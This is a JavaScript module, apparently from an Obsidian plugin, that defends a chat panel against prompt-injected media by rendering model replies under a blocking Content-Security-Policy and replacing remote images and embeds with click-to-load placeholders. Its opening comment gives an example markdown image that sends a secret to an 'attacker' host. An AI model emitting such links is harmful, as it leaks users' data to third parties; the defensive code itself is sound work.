// Model replies can carry prompt-injected media such as ![](https://attacker/?d=<secret>). The browser fetches any
// media URL as soon as an element with that URL exists in a document without a blocking policy, so replies are
// rendered into a staging document whose Content-Security-Policy forbids remote loads, remote media is swapped for
// click-to-load placeholders, and only then is the result moved into the chat panel.

// The pseudo-URL recorded for an iframe srcdoc, which has no address to review or strip.
const INLINE_DOCUMENT = "//srcdoc";
const LOCAL_PROTOCOLS = new Set(["app:", "data:", "blob:", "capacitor:"]);
const URL_ATTRIBUTES = ["src", "srcset", "poster", "data", "href", "xlink:href", "background"];
const MEDIA_SELECTOR = "img, picture, video, audio, source, track, iframe, frame, embed, object, input, image, use, link, table, tbody, thead, tfoot, tr, td, th";
const CSS_URL = /url\(\s*(['"]?)(.*?)\1\s*\)|@import\s+(['"])(.*?)\3/gi;

function isRemoteUrl(value) {
  if (typeof value !== "string") return false;
  const url = value.replace(/[\t\r\n\f]/g, "").trim();
  if (!url) return false;
  // Protocol-relative URLs inherit a scheme from the document and may reach the network.
  if (url.startsWith("//") || url.startsWith("\\\\")) return true;
  const scheme = /^([a-z][a-z0-9+.-]*):/i.exec(url);
  return scheme ? !LOCAL_PROTOCOLS.has(scheme[1].toLowerCase() + ":") : false;
}

// srcset is a comma-separated list of "url descriptor" candidates.
function srcsetUrls(value) {
  return typeof value === "string"
    ? value.split(",").map(candidate => candidate.trim().split(/\s+/)[0]).filter(Boolean)
    : [];
}

function cssUrls(text) {
  const urls = [];
  if (typeof text !== "string") return urls;
  CSS_URL.lastIndex = 0;
  for (let match; (match = CSS_URL.exec(text));) urls.push(match[2] ?? match[4]);
  return urls;
}

function remoteUrlsOf(element) {
  const urls = [];
  for (const name of URL_ATTRIBUTES) {
    const value = element.getAttribute?.(name);
    if (value === null || value === undefined) continue;
    urls.push(...(name === "srcset" ? srcsetUrls(value) : [value]));
  }
  // srcdoc documents can load anything, so they count as remote content.
  if (element.hasAttribute?.("srcdoc")) urls.push(INLINE_DOCUMENT);
  return urls.filter(isRemoteUrl);
}

function mediaKind(element) {
  const tag = element.tagName.toLowerCase();
  return tag === "img" || tag === "image" || tag === "picture" ? "image"
    : tag === "video" ? "video" : tag === "audio" ? "audio" : "embedded content";
}

function hostOf(url) {
  if (url === INLINE_DOCUMENT) return "";
  try { return new URL(url.startsWith("//") ? `https:${url}` : url).host; } catch { return ""; }
}

// Every remote URL of a media element, including those of its <source> and <track> children.
function mediaUrls(element) {
  return [...new Set([element, ...element.querySelectorAll("*")].flatMap(remoteUrlsOf))];
}

function placeholder(doc, element, urls, onActivate) {
  const kind = mediaKind(element);
  const host = hostOf(urls.find(url => url !== INLINE_DOCUMENT) || "");
  const button = doc.createElement("button");
  button.className = "llms-remote-media";
  button.type = "button";
  button.textContent = `Load remote ${kind}${host ? ` from ${host}` : ""}`;
  button.title = `Blocked until you review it, because loading it contacts ${host || "a remote server"}.`;
  button.setAttribute("aria-label", button.textContent);
  button.addEventListener("click", event => {
    event.preventDefault();
    event.stopPropagation();
    onActivate(button, element, { kind, urls });
  });
  return button;
}

// Replaces remote media in `root` (which must belong to the staging document) with placeholders and strips remote CSS.
//   allow(element, { kind, urls })  return true to keep an element as is (for example an allowlisted, low-risk host)
//   onActivate(button, element, { kind, urls })  runs when a placeholder is clicked
// Returns the number of blocked items.
function gateRemoteMedia(root, { allow = () => false, onActivate = loadFull } = {}) {
  const doc = root.ownerDocument;
  let blocked = 0;
  for (const style of [...root.querySelectorAll("style")]) {
    style.remove();
    blocked++;
  }
  for (const element of [...root.querySelectorAll("[style]")]) {
    element.removeAttribute("style");
  }
  for (const element of [...root.querySelectorAll("[background]")]) {
    element.removeAttribute("background");
  }
  for (const element of [...root.querySelectorAll(MEDIA_SELECTOR)]) {
    // Descendants of an element that was already handled are no longer under `root` or are inside a kept element.
    if (!root.contains(element) || element.parentElement?.closest("[data-llms-remote-allowed]")) continue;
    const tag = element.tagName.toLowerCase();
    if (tag === "input" && element.getAttribute("type")?.toLowerCase() !== "image") continue;
    // A <source> or <track> is handled together with its <picture>, <video> or <audio>.
    const parentMedia = tag === "source" || tag === "track" ? element.parentElement?.closest("picture, video, audio") : null;
    const target = parentMedia && root.contains(parentMedia) ? parentMedia : element;
    const urls = mediaUrls(target);
    if (!urls.length || !target.parentNode) continue;
    const details = { kind: mediaKind(target), urls };
    if (!urls.includes(INLINE_DOCUMENT) && allow(target, details)) {
      target.setAttribute("data-llms-remote-allowed", "");
      continue;
    }
    target.replaceWith(placeholder(doc, target, urls, onActivate));
    blocked++;
  }
  return blocked;
}

// Copies `element` into the placeholder's (live) document, which starts loading it.
function loadFull(button, element) {
  button.replaceWith(button.ownerDocument.importNode(element, true));
}

function strippedUrl(url) {
  try {
    const parsed = new URL(url.startsWith("//") ? `https:${url}` : url);
    return `${parsed.origin}${parsed.pathname}`;
  } catch {
    return url;
  }
}

// A copy of `element` whose remote URLs have no query string or fragment. Inline srcdoc documents are dropped.
function withoutQueries(element) {
  const copy = element.cloneNode(true);
  for (const node of [copy, ...copy.querySelectorAll("*")]) {
    node.removeAttribute("srcdoc");
    for (const name of URL_ATTRIBUTES) {
      const value = node.getAttribute(name);
      if (value === null) continue;
      node.setAttribute(name, name === "srcset"
        ? value.split(",").map(candidate => {
          const [url, ...descriptor] = candidate.trim().split(/\s+/);
          return [isRemoteUrl(url) ? strippedUrl(url) : url, ...descriptor].join(" ");
        }).join(", ")
        : isRemoteUrl(value) ? strippedUrl(value) : value);
    }
  }
  return copy;
}

// Placeholder click handler that asks `review({ kind, urls })` how to proceed: "full" loads the element as written,
// "stripped" loads it without query strings and fragments, anything else leaves the placeholder.
function reviewedActivation(review) {
  return async (button, element, details) => {
    if (button.disabled) return;
    button.disabled = true;
    try {
      const decision = await review(details);
      if (decision === "full") loadFull(button, element);
      else if (decision === "stripped") loadFull(button, withoutQueries(element));
    } finally {
      button.disabled = false;
    }
  };
}

// Remote media in staging is blocked by this policy, so nothing is fetched before it is gated. Local app resources
// (vault images, embeds) still load.
const STAGING_POLICY = "default-src 'none'; img-src app: data: blob: capacitor:; media-src app: data: blob: capacitor:; " +
  "font-src app: data:; style-src 'unsafe-inline' app:";

// A hidden, same-origin iframe whose document carries STAGING_POLICY. Obsidian's renderer needs a document with a
// window (an inert `createHTMLDocument` never finishes rendering), so this is the staging area.
async function stagingFrame(doc) {
  const frame = doc.createElement("iframe");
  frame.setAttribute("aria-hidden", "true");
  frame.tabIndex = -1;
  frame.style.display = "none";
  frame.srcdoc = `<!doctype html><meta http-equiv="Content-Security-Policy" content="${STAGING_POLICY}"><body></body>`;
  const loaded = new Promise(resolve => frame.addEventListener("load", resolve, { once: true }));
  doc.body.appendChild(frame);
  await loaded;
  return frame;
}

// Renders Markdown with `render(markdown, container)` into a staging container that cannot load remote content,
// gates remote media, then moves the result into `node`. Returns the number of blocked items.
//   options.allow   see gateRemoteMedia
//   options.review  see reviewedActivation; without it a click loads the item as written
async function renderGatedMarkdown(node, markdown, render, { allow, review, isCurrent = () => true } = {}) {
  const doc = node.ownerDocument;
  const frame = await stagingFrame(doc);
  try {
    if (!isCurrent()) return 0;
    const stagingDoc = frame.contentDocument;
    // Created by the panel's document so Obsidian's DOM helpers are present, then moved under the policy.
    const staging = stagingDoc.adoptNode(doc.createElement("div"));
    stagingDoc.body.appendChild(staging);
    await render(markdown, staging);
    if (!isCurrent()) return 0;
    const blocked = gateRemoteMedia(staging, { allow, ...(review && { onActivate: reviewedActivation(review) }) });
    node.replaceChildren(...[...staging.childNodes].map(child => doc.adoptNode(child)));
    // Allowed media was blocked by the staging policy; a fresh copy in the panel's document loads it.
    for (const allowed of node.querySelectorAll("[data-llms-remote-allowed]")) {
      allowed.removeAttribute("data-llms-remote-allowed");
      allowed.replaceWith(allowed.cloneNode(true));
    }
    return blocked;
  } finally {
    frame.remove();
  }
}

module.exports = { INLINE_DOCUMENT, isRemoteUrl, srcsetUrls, cssUrls, strippedUrl, gateRemoteMedia, renderGatedMarkdown };
